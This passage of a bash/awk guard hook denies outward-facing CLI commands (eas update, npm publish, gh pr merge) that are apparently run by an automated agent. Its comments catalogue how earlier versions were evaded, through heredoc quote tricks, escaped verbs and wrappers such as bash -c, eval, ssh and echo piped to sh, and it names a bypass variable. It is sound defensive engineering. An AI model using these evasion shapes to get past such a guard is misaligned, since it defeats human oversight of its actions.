# a `${CMD%...}` loop or `${CMD##*[!...]}` took 16-19 s, `${CMD//[!...]/}` 0.12 s (measured).
case "$CMD" in *$'\n') CMD=$(printf '%s' "$CMD") ;; esac
case "$CMD" in
  *'<<'*|*-h*)
    if _OUT_INERT=$(printf '%s' "$CMD" | _out_inert_prepass 2>/dev/null) && { [ -n "$_OUT_INERT" ] || [ -z "$CMD" ]; } \
       && [ "$(printf '%s' "$CMD" | tr -dc '\n' | wc -c)" = "$(printf '%s' "$_OUT_INERT" | tr -dc '\n' | wc -c)" ]; then
      CMD=$_OUT_INERT
    fi ;;
esac

# ---------- HEREDOC QUOTE CLOSE (owner ruling 2026-10-24) ----------
# The renderings below (cmd_bare, cmd_words and the deep/vanish passes) carry quote state across
# lines and know nothing of heredocs, so a lone quote in one heredoc's BODY (`cat <<'X'` / `'` /
# `X`) opened a span that ran past the terminator and hid a later `eas update`
# (docs/harness-residuals.md, 2026-10-23). The shell ends a heredoc body at its terminator line
# whatever quotes the body holds. This pass finds each heredoc with the same flat quote model as
# cmd_bare (an unquoted `<<`, not `<<<`; delimiter quotes and backslashes removed; `<<-` strips
# leading tabs; bodies start after the line that opened them, in order) and, when the body has left
# a quote open, INSERTS the matching closing quote just before the terminator. Body text is left
# exactly as it was, so cat/data/bash heredoc bodies stay visible (2026-09-22 ruling) and quotes
# inside a body still blank what they blanked before; only the carry past the terminator is cut.
# It only ever adds one quote character before a terminator line. Fixed in this one place, not in
# each scanner, so every rendering sees the same text. When nothing was inserted (or awk fails)
# the pass exits non-zero and $CMD is kept byte for byte.
_out_heredoc_close() {
  awk '
    # Delimiter of the heredoc whose `<<` ends just before position p; sets DASH for `<<-`.
    function delim(p,   w, c, q) {
      DASH = 0
      if (substr(buf, p, 1) == "-") { DASH = 1; p++ }
      while (substr(buf, p, 1) == " " || substr(buf, p, 1) == "\t") p++
      w = ""; q = ""
      while (p <= n) {
        c = substr(buf, p, 1)
        if (q != "") { if (c == q) q = ""; else w = w c; p++; continue }
        if (c == SQ || c == DQ) { q = c; p++; continue }
        if (c == BS) { w = w substr(buf, p + 1, 1); p += 2; continue }
        if (index(" \t\n;&|()<>", c)) break
        w = w c; p++
      }
      return w
    }
    BEGIN { SQ = sprintf("%c", 39); DQ = "\""; BS = "\\" }
    { buf = buf $0 "\n" }
    END {
      # st: cmd_bare states (0 none, 1 single, 2 double, 3 ANSI-C). QW/QD: queued delimiters and
      # their `<<-` flags; qh: the one whose body is being read; body: inside a body.
      # ar/sb: inside `((`…`))` (paren depth) or `$[`…`]`, where `<<` is a shift, not a heredoc. A
      # misread one turned a line that only LOOKED like its terminator into a false close, and the
      # real closing quote after it then opened a span (measured on the draft: `echo $((1<<3))` + a
      # quoted `3` line hid a later eas update). Only the `<<` there is skipped; declining the whole
      # pass instead let one `echo $((1))` anywhere bring the desync back.
      # pb/bk: inside `${`…`}` (brace depth) or an unclosed `[` in the current word (`a[1<<X]=1`),
      # where `<<` is not a redirection either (security review of #1555, measured DENY->ALLOW).
      n = length(buf); st = 0; out = ""; nq = 0; qh = 1; body = 0; cm = 0; ar = 0; sb = 0; pb = 0; bk = 0
      for (i = 1; i <= n; i++) {
        if (body && (i == 1 || substr(buf, i - 1, 1) == "\n")) {
          e = index(substr(buf, i), "\n"); line = (e ? substr(buf, i, e - 1) : substr(buf, i))
          t = line; if (QD[qh]) sub(/^\t+/, "", t)
          if (t == QW[qh]) {
            if (st == 1 || st == 3) { out = out SQ; ins = 1 } else if (st == 2) { out = out DQ; ins = 1 }
            st = 0; out = out line; i += length(line)
            if (i <= n) out = out "\n"
            qh++; if (qh > nq) body = 0
            continue
          }
        }
        c = substr(buf, i, 1)
        if (c == "\n") cm = 0
        if (st == 0) {
          if (c == BS) { out = out c substr(buf, i + 1, 1); i++; continue }
          # A `<<` after a word-start `#` is comment text. Quotes there still toggle st, because
          # st must track cmd_bare (which has no comment model) for the inserted close to match.
          if (c == "#" && (i == 1 || index(" \t\n;&|()<>", substr(buf, i - 1, 1)))) cm = 1
          if (!ar && c == "(" && substr(buf, i + 1, 1) == "(") { ar = 2; out = out "(("; i++; continue }
          if (ar && c == "(") ar++; else if (ar && c == ")") ar--
          if (!sb && c == "$" && substr(buf, i + 1, 1) == "[") { sb = 1; out = out "$["; i++; continue }
          if (sb && c == "]") sb = 0
          if (c == "$" && substr(buf, i + 1, 1) == "{") { pb++; out = out "${"; i++; continue }
          if (pb && c == "}") pb--
          if (c == "[") bk = 1; else if (c == "]" || index(" \t\n;&|()", c)) bk = 0
          if (!body && !cm && !ar && !sb && !pb && !bk && c == "<" && substr(buf, i + 1, 1) == "<" && substr(buf, i + 2, 1) != "<" \
              && (i == 1 || substr(buf, i - 1, 1) != "<")) {
            w = delim(i + 2); if (w != "") { nq++; QW[nq] = w; QD[nq] = DASH }
            out = out "<<"; i++; continue
          }
          if (c == "\n" && !body && nq >= qh) body = 1
          if (c == "$" && (substr(buf, i + 1, 1) == SQ || substr(buf, i + 1, 1) == DQ)) {
            st = (substr(buf, i + 1, 1) == SQ) ? 3 : 2; ocm = cm; out = out c substr(buf, i + 1, 1); i++; continue
          }
          if (c == SQ) { st = 1; ocm = cm } else if (c == DQ) { st = 2; ocm = cm }
        } else if (st == 1) { if (c == SQ) st = 0 }
        else {
          if (c == BS) { out = out c substr(buf, i + 1, 1); i++; continue }
          if ((st == 2 && c == DQ) || (st == 3 && c == SQ)) st = 0
        }
        out = out c
      }
      # Substitute the result only if it ends with every quote closed: declining keeps the old
      # reading of a command whose quotes do not close (which denied).
      if (!ins) exit 1
      # Exit 2 (rows HQ): a quote is left open at the end. The output is printed but is NOT a
      # replacement for the command; the guard adds renderings of it to the union, so it can
      # only add denies. Two shapes need it. The open quote was opened inside a COMMENT, which
      # bash never reads as a quote (a heredoc body holding an apostrophe, then the gated
      # command with a comment holding one). Or it is a real unclosed quote: bash stops there
      # with a syntax error, but bash -c and eval have already run every complete line before
      # it, so "nothing after it runs" (the earlier claim here) does not cover those lines.
      # (No apostrophe may appear in this comment: the awk program is single-quoted.)
      if (st != 0) { printf "%s", out; exit 2 }
      printf "%s", out
    }'
}
# No `<<`, no heredoc: skip the extra awk process on the common path.
# _OUT_HDC_NC (rows HQ): the pass's output when it ends with a quote still open (exit 2). A
# heredoc body's quote, closed at its terminator, followed by a quote in a later comment
# (`cat <<X`, `it's`, `X`, then the gated command with `# '`) left that quote open to the end,
# the pass discarded its result, and the body's quote hid the gated line from every
# rendering. NOT substituted for $CMD: the two $WORDS_HDC_* renderings below are ADDED to the
# union beside the comment-blind ones, so it can only add denies (and remove an --auto grant).
# The first version read it INSTEAD of $CMD in the comment-blind renderings, which swapped a
# rendering rather than adding one: a heredoc body line `# '` was then stripped as a comment
# and the gated line vanished, DENY on main -> ALLOW (HQ security review).
_OUT_HDC_NC=""
case "$CMD" in *'<<'*)
  _OUT_HDC=$(printf '%s' "$CMD" | _out_heredoc_close 2>/dev/null); _out_hdc_rc=$?
  if [ "$_out_hdc_rc" -eq 0 ]; then
    CMD=$_OUT_HDC
  elif [ "$_out_hdc_rc" -eq 2 ]; then
    _OUT_HDC_NC=$_OUT_HDC
  fi ;;
esac

BARE=$(printf '%s' "$CMD" | cmd_bare)
# WORDS is the argv-faithful rendering (lib/cmd-detect.sh): quote characters
# deleted so `eas "update"` / `eas up"date"` read as the `eas update` the shell
# actually builds, with separators INSIDE a span neutralised so a `;` in a commit
# message still cannot open a command position. $BARE survives for exactly ONE
# job, in the blank-rendering detector just below: a wholly-quoted command
# (`'eas update'`) BLANKS to nothing under cmd_bare while cmd_words renders it as
# a single word, and that difference is what routes it to the crude smell test
# instead of the precise matchers. Nothing else reads $BARE — do not delete it
# without deleting that detector's $BARE half too, and see the
# "wholly-quoted command" assertions in test-guard-outward-cli.sh, which exist
# precisely so that deletion goes red.
#
# UPDATED (todo P1-2026-08-17-quoted-command-substitution-inert, archived):
# every INVOCATION pattern below now matches $WORDS_DEEP (defined further
# down, right after this file's own broken-awk empty check), NOT plain
# $WORDS — $WORDS_DEEP additionally surfaces a verb hidden inside a LIVE
# command substitution, which plain cmd_words still (correctly, for its OTHER
# consumers) renders as an opaque quoted token. The ONE exception is the
# `gh pr merge --auto` carve-out's $CLAUSE extraction, which deliberately
# stays on plain $WORDS — see the CLAUSE assignment's own comment.
WORDS=$(printf '%s' "$CMD" | cmd_words)

# `declare -F cmd_bare` above proves the function is DEFINED, not that it
# WORKS. cmd_bare is implemented in awk; with jq/grep/sed present but awk
# ABSENT from PATH the lib sources cleanly, `declare -F` succeeds, the
# lib-unsourceable branch above is skipped — and cmd_bare then emits NOTHING,
# so every `grep -Eq … <<< "$BARE"` below finds nothing and this hook falls
# through to `exit 0` with ZERO fallback protection. Reproduced in review round
# 3 with a plain, unsplit `eas update --branch preview --platform all`, plus
# `npm publish` and `gh pr merge 42` — all ALLOWED, no crafting needed. Treat
# an all-blank $BARE from a non-blank $CMD as "the blanking primitive failed"
# and degrade to the crude smell test, mirroring the two branches above.
# Checked for BOTH renderings: cmd_words shares cmd_bare's awk backend, so a
# broken awk blanks them together — but asserting only one of the two would let a
# future divergence (a cmd_words-specific breakage) fall through silently.
if { [[ ! "$BARE" =~ [^[:space:]] ]] || [[ ! "$WORDS" =~ [^[:space:]] ]]; } \
   && [[ "$CMD" =~ [^[:space:]] ]]; then
  if crude_smells_outward "$CMD"; then
    deny "guard-outward-cli: the quote-aware rendering came back empty for a non-empty command - either its awk backend is missing/broken, or the command's entire text is quoted - so the precise matchers below cannot see it. Failing closed via the crude smell test for a command that looks like an outward-facing CLI mutation. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
  fi
  # A command whose EVERY character is backslash-escaped (`\n\p\m \p\u\b\l\i\s\h`) also blanks
  # here: each `\x` is a two-character span. bash runs it as `npm publish`, and the crude test
  # missed it because it reads `\n` as a newline and eats the letter (security review of rows
  # BS, allowed on main too). When the unescaped text (lib/cmd-detect.sh's cmd_unescape) does
  # NOT blank, the awk backend works and the command is not all quoted, so the precise path runs
  # on: $WORDS_UNESC below holds the command. $WORDS and $BARE stay blank, so no carve-out can be
  # granted from them. A lib without cmd_unescape, or a broken awk, leaves the old allow.
  _out_unesc_bare=""
  case "$CMD" in
    *\\*) declare -F cmd_unescape >/dev/null && _out_unesc_bare=$(cmd_unescape "$CMD" | cmd_bare) ;;
  esac
  [[ "$_out_unesc_bare" =~ [^[:space:]] ]] || allow
fi

# WORDS_DEEP additionally surfaces a verb hidden inside a LIVE (unquoted or
# double-quoted) $(...)/backtick command substitution — see lib/cmd-detect.sh's
# cmd_words_deep for the mechanism and
# docs/solutions/logic-errors/quoted-command-substitution-always-executes-2026-08-17.md
# for the bug this closes: `echo "$(eas update --branch preview --platform
# all)"` genuinely executes regardless of the surrounding double quotes, and
# plain $WORDS blanked it to an opaque token, same as any other quoted DATA.
#
# COMPUTED AFTER the empty-rendering check above, deliberately: WORDS_DEEP's
# own emptiness is not independently checked here — it is derived from the
# SAME awk backend already proven working by that check (cmd_words_deep calls
# plain cmd_words first, unconditionally), so a broken awk is already caught
# before this line ever runs.
#
# USED ONLY BY DENY-SHAPED / OCCURRENCE-COUNTING checks below, never by
# $WORDS's ONE grant-shaped consumer (the `gh pr merge --auto` carve-out's
# $CLAUSE extraction, further down) — see lib/cmd-detect.sh's cmd_words_deep
# header for why unioning substitution content into a GRANT-shaped read would
# be a deny→allow regression worse than the bug being fixed. $WORDS itself
# stays completely unmodified so that one read keeps its existing contract.
WORDS_DEEP=$(cmd_words_deep "$CMD")

# STRING WRAPPERS (2026-11-27, all ALLOWED on `main`). A quoted string that a wrapper runs as
# code -- `bash -c 'eas update'`, `eval "npm publish"`, `ssh host 'eas update'`, `su ci -c`,
# `script -c`, `env -S`, `watch '...'`, `flock F -c`, `nodemon --exec`, `parallel ::: '...'`,
# `trap '...' EXIT`, `bash <<< '...'`, `echo '...' | sh` -- is one word to every rendering above
# (cmd_bare blanks it, cmd_words turns its spaces into `x`), so the outward command inside was
# invisible. This block finds each such word, splices its body back into a copy of the command
# as plain commands (`bash -c ; eas update ;`), and judges the copy with this same hook. The
# copy can only ADD a deny: the original is still judged in full below. `_out_sw_scan` (one awk
# pass, linear in the command) lists every quoted word whose value holds a space or an operator,
# with the text of its simple command before it (quoted content blanked), and every
# `echo`/`printf` argument list piped onward, with the next command's text. Which wrappers count
# is decided here in bash, on that text:
#   * a shell (`sh`, `bash`, `zsh`, `dash`, `ksh`, ...) with a `-c` flag, or a here-string into
#     one, AFTER ANY WORDS of its simple command -- so `docker exec app sh -c`, `find . -exec sh
#     -c`, `sudo -u ci bash -c` are all seen, and so is `echo sh -c '...'` (an over-read: the
#     copy denies only when the body itself holds an outward command);
#   * in command position, past the usual prefix and wrapper words: `eval`, `trap`, `ssh`/
#     `autossh`/`slogin`/`rsh [flags] [HOST]`, `mosh ... --`, `su`/`runuser ... -c`, `script ...
#     -c`, `env ... -S`, `watch [flags]`, `flock ... -c`, `nodemon ... --exec`, `parallel`/`sem
#     ... :::`, and `tmux`/`screen` with any words (a quoted argument there is usually a command);
#   * an `echo`/`printf` argument list piped into a shell or `parallel`.
#   * an `ssh -o ProxyCommand=...` (or LocalCommand, KnownHostsCommand, RemoteCommand) value.
# Quoted and escaped wrapper names count (`'bash' -c`, `ev''al`): the context is quote-removed
# words. `$'...'` bodies are decoded as bash does (`\x20`, `\145`, `\u`), printf formats are
# filled, and a pipe is followed through filters to a shell (`| tee x | sh`, `| (bash)`,
# `| source /dev/stdin`). Heredoc bodies are read as code when the command names a shell or a
# runner anywhere (`cat <<EOF | sh`, `<<EOF bash`, `sudo -s <<EOF`, a script written then run) or
# when a heredoc never closes; otherwise they are text (a commit message, a file). `<<` inside
# `${ }`, `$[ ]` or arithmetic opens no heredoc, and a continued `<<` line starts its body after
# the continuation, a quote or a `$( )` that the line leaves open. `$( )` and backticks push
# the words of the outer command, so one between a wrapper and its body is skipped
# (`bash -c $(true) '...'`); a word glued after them is judged both as a command word and not.
# In an unquoted-delimiter heredoc body, each `$( )` or backtick span is judged as a command.
# The needle test matches the text as written or with its expansions dropped; a body is listed
# only when its context names a wrapper word, so ordinary quoted strings do not count. Bodies are
# judged at most two levels deep; past that, past 100 bodies or 64 KB of them, for a body that
# does not parse on its own, or for a command holding the scan's \001/\002 separators, this
# denies. The child does not honour the inline bypass. Not read: an option glued to its value
# (`su --command='...'`, `bash -c'...'`), a body built at run time (`bash -c "$CMD"`,
# `sh -c '"$@"' _ eas update`), a wrapper inside a double-quoted substitution
# (`echo "$(bash -c '...')"`), process substitution (`bash <(echo ...)`), and an echo argument
# list over 64 KB.
_out_sw_scan() {
  awk '
  # Records, each ended by \001 with fields split by \002: Q (a quoted word: start, end, the
  # words of its simple command before it, its value) and P (an echo/printf/yes argument list
  # piped onward: start, end, a later command of the pipeline, the text it prints). X: past
  # 5000 records. Words in the context are quote-removed, spaces inside one word become x.
  # A word begun right after a closing `)` or backtick is glued to the substitution before it.
  # Bash may run it (`$(true)bash -c ...`) or not (`x=$(true)# eval ...`), so a body after it is
  # judged in both contexts: ctx has every word, ctxg leaves glued words out.
  function startw(p) { if (!inword) { inword = 1; wstart = p; wval = ""; wb = ""; wq = 0; glued = !cb } }
  function base(w) { sub(/.*\//, "", w); return w }
  # Appends go through a 1 KB buffer: `s = s c` copies s in mawk and BSD awk, so a 150 KB
  # quoted word appended one byte at a time took 6 s there.
  function wadd(x) { wb = wb x; if (length(wb) > 1024) { wval = wval wb; wb = "" } }
  function chr(n) { n = n % 256; return (n == 0) ? "" : sprintf("%c", n) }
  function hexv(h,   k, v) { v = 0; h = tolower(h); for (k = 1; k <= length(h); k++) v = v * 16 + index("0123456789abcdef", substr(h, k, 1)) - 1; return v }
  # Backslash escapes the way bash decodes $'"'"'...'"'"' and printf: \n \t \xHH \NNN \uHHHH \cX ...
  function unesc(s,   r, k, n, c, d, m) {
    r = ""; n = length(s)
    for (k = 1; k <= n; k++) {
      c = substr(s, k, 1)
      if (c != "\\" || k == n) { r = r c; continue }
      c = substr(s, ++k, 1)
      if (c == "n") r = r "\n"; else if (c == "t") r = r "\t"; else if (c == "r") r = r "\r"
      else if (c == "a") r = r chr(7); else if (c == "b") r = r chr(8); else if (c == "f") r = r chr(12)
      else if (c == "v") r = r chr(11); else if (c == "e" || c == "E") r = r chr(27)
      else if (c == "x" || c == "u" || c == "U") {
        m = (c == "x") ? 2 : (c == "u") ? 4 : 8; d = ""
        while (length(d) < m && k < n && index("0123456789abcdefABCDEF", substr(s, k + 1, 1))) d = d substr(s, ++k, 1)
        if (d == "") r = r "\\" c; else { m = hexv(d); r = r ((m < 256) ? chr(m) : "?") }
      }
      else if (c ~ /[0-7]/) {
        d = c; while (length(d) < 3 && k < n && substr(s, k + 1, 1) ~ /[0-7]/) d = d substr(s, ++k, 1)
        m = 0; for (c = 1; c <= length(d); c++) m = m * 8 + substr(d, c, 1); r = r chr(m)
      }
      else if (c == "c" && k < n) { r = r chr(ORD[substr(s, ++k, 1)] % 32) }
      else r = r c
    }
    return r
  }
  # printf FORMAT ARGS: each conversion takes the next argument (%b decoding it), and the
  # format repeats while arguments remain, as printf does.
  # Capped: the format is read at most 200000 characters in all and the output stops at 64 KB
  # (a 3 KB printf with 1000 arguments ran past the timeout with mawk), appends buffered.
  function pfmt(   r, rb, k, n, c, a, f, g, rd) {
    f = av[1]; n = length(f); a = 2; r = ""; rb = ""; rd = 0
    for (g = 0; g < 1000 && rd < 200000 && length(r) < 65536; g++) {
      for (k = 1; k <= n; k++) {
        c = substr(f, k, 1)
        if (c == "%" && k < n) {
          c = substr(f, ++k, 1)
          if (c == "%") { rb = rb "%"; continue }
          while (k < n && c ~ /[-+ #0-9.]/) c = substr(f, ++k, 1)
          if (c == "b") rb = rb unesc((a <= na) ? av[a++] : "")
          else rb = rb ((a <= na) ? av[a++] : "")
        } else if (c == "\\" && k < n) { rb = rb unesc(substr(f, k, 2)); k++ }
        else rb = rb c
        if (length(rb) > 1024) { r = r rb; rb = "" }
      }
      rd += n
      if (a > na || a == 2) break
    }
    return r rb
  }
  # Drops every ${...}, $(...) and backtick span, in one pass (no nesting: an unclosed one drops
  # the rest). Linear: gsub with [^}]* on an unclosed `${` repeated 40000 times took 16 s.
  function strx(t,   r, b, k, n, c, m, c2) {
    n = length(t); r = ""; b = ""; m = 0
    for (k = 1; k <= n; k++) {
      c = substr(t, k, 1)
      if (m == 0) {
        if (c == "$" && k < n) { c2 = substr(t, k + 1, 1); if (c2 == "{" || c2 == "(") { m = (c2 == "{") ? 1 : 2; k++; continue } }
        if (c == "`") { m = 3; continue }
        b = b c; if (length(b) > 1024) { r = r b; b = "" }
      } else if ((m == 1 && c == "}") || (m == 2 && c == ")") || (m == 3 && c == "`")) m = 0
    }
    return r b
  }
  # A needle of the fast path as a word, in the text with quotes, backslashes and
  # backslash-newlines removed, or in that text with its expansions also dropped
  # (`e${U}as update`). Either may match: the second can only add one.
  function needle(v,   t, u) {
    t = tolower(v)
    u = t; gsub(/\\\n/, "", u); gsub(/[\047"\\]/, "", u)
    if (u ~ NEEDLE) return 1
    if (index(t, "$") || index(t, "`")) { u = strx(t); gsub(/\\\n/, "", u); gsub(/[\047"\\]/, "", u); if (u ~ NEEDLE) return 1 }
    return 0
  }
  function rec(t, a, b, x, v) {
    if (++nrec > 5000) { printf "X\002\002\002\002\001"; done = 1; exit }
    printf "%s\002%d\002%d\002%s\002%s\001", t, a, b, x, v
  }
  function ctxadd(x, g) {
    if (length(ctx) <= 4096) ctx = (ctx == "") ? x : ctx " " x
    if (!g && length(ctxg) <= 4096) ctxg = (ctxg == "") ? x : ctxg " " x
  }
  function emitword(endp,   r) {
    if (wb != "") { wval = wval wb; wb = "" }
    if (inword) {
      # Listed only when the context names a wrapper at all (the bash side matches these
      # words; a shell, ssh and ProxyCommand all hold "sh"), so the quoted strings of an
      # ordinary script (`echo "npm ci"`, `grep -q "npm"`) do not count toward the cap.
      if (wq && wval ~ /[[:space:];&|<>()`$]/ && needle(wval)) {
        if (length(ctx) > 4096 || ctx ~ WCTX) rec("Q", wstart, endp, (length(ctx) > 4096) ? "LONG" : ctx, wval)
        if (ctxg != ctx && (length(ctxg) > 4096 || ctxg ~ WCTX)) rec("Q", wstart, endp, (length(ctxg) > 4096) ? "LONG" : ctxg, wval)
      }
      # In the context an expansion counts as empty (`"$(true)"eval` runs eval), `$SHELL` and
      # `$BASH` as a shell, and an unquoted lone `$NAME` may be empty, so a body after it is
      # judged with it and without it (as a glued word is).
      if (wval ~ /^\$\{?(SHELL|BASH)([^A-Za-z0-9_]|$)/) r = "sh"
      else { r = strx(wval); gsub(/[[:space:]]/, "x", r) }
      # A redirect target (`2>/dev/null`, `>&1`, `2>"$(mktemp)"`) stays in the context, as a
      # placeholder when it renders empty, so the redirect pattern does not take the next word
      # as its target; it is never the command or one of its arguments (rows RT).
      if (rtgt && r == "") r = "x"
      if (!wq && wval ~ /^\$[A-Za-z_][A-Za-z0-9_]*$/) glued = 1
      if (r != "" || glued) ctxadd(r, glued)
      glued = 0
      if (rtgt) rtgt = 0
      else {
        if (base(r) ~ RUNNER || (nw == 0 && r ~ /^\.?\.?\//)) anyshell = 1
        if (first == "" && (wval == "command" || wval == "builtin")) { }
        else if (first == "") { first = base(wval); skipping = 1 }
        else if (skipping && ((first == "echo" && wval ~ /^-[neE]+$/) || (first == "printf" && wval == "--"))) { }
        else if (alen < 65536) { skipping = 0; if (argstart < 0) argstart = wstart; av[++na] = wval; alen += length(wval) + 1; argend = endp }
        nw++
      }
    }
    inword = 0; wval = ""; wb = ""; wq = 0
  }
  function endcmd(term, endp,   v, k) {
    emitword(endp)
    if (pend) {
      if (nw > 0) { rec("P", ps, pe, (length(ctx) > 4096) ? "LONG" : ctx, pv); if (term != "|" && term != "(" && term != ")") pend = 0 }
      else if (term != "|" && term != "(" && term != ")") pend = 0
    }
    if (term == "|" && (first == "echo" || first == "printf" || first == "yes") && na > 0) {
      if (first == "printf") v = pfmt(); else { v = av[1]; for (k = 2; k <= na; k++) v = v " " av[k] }
      if (needle(v)) { pend = 1; ps = argstart; pe = argend; pv = v }
    }
    nw = 0; na = 0; alen = 0; first = ""; argstart = -1; skipping = 0; ctx = ""; ctxg = ""; rtgt = 0
    cb = 1
  }
  # `$(` and an opening backtick push the words of the outer command and start a new one; the
  # closing `)` or backtick ends the inner one and restores the outer, so a word after the
  # substitution continues it (`bash -c $(true) BODY`). A plain `(` opens a subshell.
  function push(t,   k) {
    emitword(pos)
    # A substitution as a redirect target (`2>$(mktemp)`) is that target: a placeholder word.
    if (rtgt) { ctxadd("x"); rtgt = 0 }
    pt[++pz] = t; sc[pz] = ctx; scg[pz] = ctxg; snw[pz] = nw; sfi[pz] = first; ssk[pz] = skipping
    sas[pz] = argstart; sae[pz] = argend; sal[pz] = alen; sna[pz] = (na <= 64) ? na : 0
    for (k = 1; k <= sna[pz]; k++) sav[pz, k] = av[k]
    if (t == "S" || t == "B") ns++
    endcmd((t == "P") ? "(" : ";", pos)
  }
  function pop(   k, t) {
    t = pt[pz]; endcmd(")", pos)
    if (t == "S" || t == "B") {
      ns--; ctx = sc[pz]; ctxg = scg[pz]; nw = snw[pz]; first = sfi[pz]; skipping = ssk[pz]
      argstart = sas[pz]; argend = sae[pz]; alen = sal[pz]; na = sna[pz]
      for (k = 1; k <= na; k++) av[k] = sav[pz, k]
    }
    pz--
    return t
  }
  # A word naming a shell or a runner anywhere in the command: heredoc bodies are then code.
  BEGIN { WCTX = "sh|eval|trap|su|runuser|flock|script|env|watch|nodemon|parallel|sem|tmux|screen|entr|foreach|compose"
          NEEDLE = "(^|[^a-z0-9_])(eas|railway|npm|pnpm|yarn|gh|npx|bun|bunx)([^a-z0-9_]|$)|update:(preview|production)"
          RUNNER = "^(r?ba|z|da|k|mk|a|fi|tc|c|y)?sh$|^(ssh|autossh|slogin|rsh|mosh|eval|source|\\.|sudo|doas|su|runuser|script|parallel|sem|at|batch|xargs|env|exec|docker|podman|kubectl|nsenter|chroot|expect|tmux|screen)$"
          off = 0; st = 0; esc = 0; inword = 0; argstart = -1; ctx = ""; ctxg = ""; nh = 0; hq = 0; nrec = 0; sd = 0; cb = 1; nb = 0
          pz = 0; ns = 0; ng = 0; lg = 0
          for (k = 1; k < 256; k++) ORD[sprintf("%c", k)] = k }
  function scanline(line, L, off0,   i, c, n2, d, op, raw) {
    endcont = 0
    for (i = 1; i <= L + 1; i++) {
      c = (i <= L) ? substr(line, i, 1) : "\n"
      pos = off0 + i - 1
      if (st == 1) { if (c == "\047") st = 0; else wadd(c); continue }
      if (st == 3) {
        if (esc) { esc = 0; araw = araw c; continue }
        if (c == "\\") { esc = 1; araw = araw c; continue }
        if (c == "\047") { st = 0; wadd(unesc(araw)); continue }
        araw = araw c; continue
      }
      if (st == 2) {
        # Inside double quotes, with $( ), backticks and their own quotes nested: sk[] holds
        # D (double quotes), S ($( )), B (backticks), Q (single quotes inside S or B).
        top = sk[sd]
        if (esc) { esc = 0; if (top == "D") { if (c == "\n") continue; if (index("$`\"\\", c)) wadd(c); else wadd("\\" c) } else wadd("\\" c); continue }
        if (top == "Q") { if (c == "\047") sd--; wadd(c); continue }
        if (c == "\\") { esc = 1; continue }
        if (top == "D") {
          if (c == "\"") { if (--sd == 0) st = 0; else wadd(c); continue }
          if (c == "$" && substr(line, i + 1, 1) == "(") { sk[++sd] = "S"; pd[sd] = 0; wadd("$("); i++; continue }
          if (c == "`") { sk[++sd] = "B"; wadd(c); continue }
          wadd(c); continue
        }
        if (c == "\047") { sk[++sd] = "Q"; wadd(c); continue }
        if (c == "\"") { sk[++sd] = "D"; wadd(c); continue }
        if (top == "S") {
          if (c == "(") pd[sd]++
          else if (c == ")") { if (pd[sd] > 0) pd[sd]--; else sd-- }
          else if (c == "`") sk[++sd] = "B"
          wadd(c); continue
        }
        if (c == "`") sd--
        wadd(c); continue
      }
      if (st == 4) { if (c == "\n") { st = 0; endcmd(";", pos); bd = 0; bk = 0 } continue }
      if (esc) {
        esc = 0; cb = 0
        if (c == "\n") { endcont = 1; continue }
        startw(pos - 1); wadd(c); wq = 1
        continue
      }
      if (c == "\\") { esc = 1; continue }
      if (c == "\047") { startw(pos); st = 1; wq = 1; cb = 0; continue }
      if (c == "\"") { startw(pos); st = 2; sd = 1; sk[1] = "D"; wq = 1; cb = 0; continue }
      if (c == "$" && i < L) {
        n2 = substr(line, i + 1, 1)
        if (n2 == "\047") { startw(pos); st = 3; araw = ""; wq = 1; i++; cb = 0; continue }
        if (n2 == "\"") { startw(pos); st = 2; sd = 1; sk[1] = "D"; wq = 1; i++; cb = 0; continue }
        if (n2 == "$") { startw(pos); wadd("$$"); i++; cb = 0; continue }
        if (n2 == "(") { push("S"); i++; if (ar > 0) ar++; else if (substr(line, i + 1, 1) == "(") ar = 1; cb = 1; continue }
        if (n2 == "{") { startw(pos); wadd("${"); i++; bd++; cb = 0; continue }
        if (n2 == "[") { startw(pos); wadd("$["); i++; bk++; cb = 0; continue }
      }
      # `#` opens a comment only where a word may begin: not after `)` or a backtick
      # (`echo $(true)#x` is one word to bash).
      if (c == "#" && !inword && cb) { st = 4; continue }
      if (c == " " || c == "\t") { emitword(pos); cb = 1; continue }
      if (c == "|") {
        if (i < L && substr(line, i + 1, 1) == "|") { endcmd(";", pos + 1); i++ }
        else if (i < L && substr(line, i + 1, 1) == "&") { endcmd("|", pos + 1); i++ }
        else endcmd("|", pos)
        continue
      }
      if (c == "(") { if (ar > 0) ar++; else if (!inword && substr(line, i + 1, 1) == "(") ar = 1; push("P"); cb = 1; continue }
      # `)` closing a `$(` leaves a word glued to it (cb 0); one closing a subshell or a case
      # pattern ends the command, and a `#` after it opens a comment.
      if (c == ")") { if (ar > 0) ar--; if (pz > 0) { if (pop() == "S") { cb = 0; continue } } else endcmd(")", pos); cb = 1; continue }
      if (c == "`") { if (pz > 0 && pt[pz] == "B") { pop(); cb = 0 } else { push("B"); cb = 1 } continue }
      # `&>` and `&>>` redirect both streams; bash never reads that `&` as a command end (rows RD).
      if (c == "&" && substr(line, i + 1, 1) == ">") {
        emitword(pos); op = c
        while (i < L && index("<>&|", substr(line, i + 1, 1))) op = op substr(line, ++i, 1)
        ctxadd(op); cb = 1; rtgt = 1
        continue
      }
      if (c == "\n" || c == ";" || c == "&") { endcmd(";", pos); if (c == "\n") { bd = 0; bk = 0 } continue }
      if (c == "<" && substr(line, i + 1, 1) == "<" && substr(line, i + 2, 1) != "<" && ar == 0 && bd == 0 && bk == 0) {
        emitword(pos); ctxadd("<<"); i += 2; strip = 0
        if (substr(line, i, 1) == "-") { strip = 1; i++ }
        while (i <= L && (substr(line, i, 1) == " " || substr(line, i, 1) == "\t")) i++
        dl = ""; dq = 0
        while (i <= L) {
          d = substr(line, i, 1)
          if (d == "\047" || d == "\"") { i++; while (i <= L && substr(line, i, 1) != d) dl = dl substr(line, i++, 1); i++; dq = 1; continue }
          if (d == "\\") { dl = dl substr(line, i + 1, 1); i += 2; dq = 1; continue }
          if (d == "$" && substr(line, i + 1, 1) == "\047") {
            i += 2; raw = ""
            while (i <= L && substr(line, i, 1) != "\047") { if (substr(line, i, 1) == "\\") raw = raw substr(line, i++, 1); raw = raw substr(line, i++, 1) }
            i++; dl = dl unesc(raw); dq = 1; continue
          }
          if (d == "$" && substr(line, i + 1, 1) == "\"") { i++; continue }
          if (d ~ /[[:space:];&|<>()]/) break
          dl = dl d; i++
        }
        if (dl != "") { if (lg == 0) { lg = ++ng; gl[lg] = NR }; hd[++nh] = dl; hs[nh] = strip; hg[nh] = lg; hu[nh] = !dq }
        i--; cb = 1; continue
      }
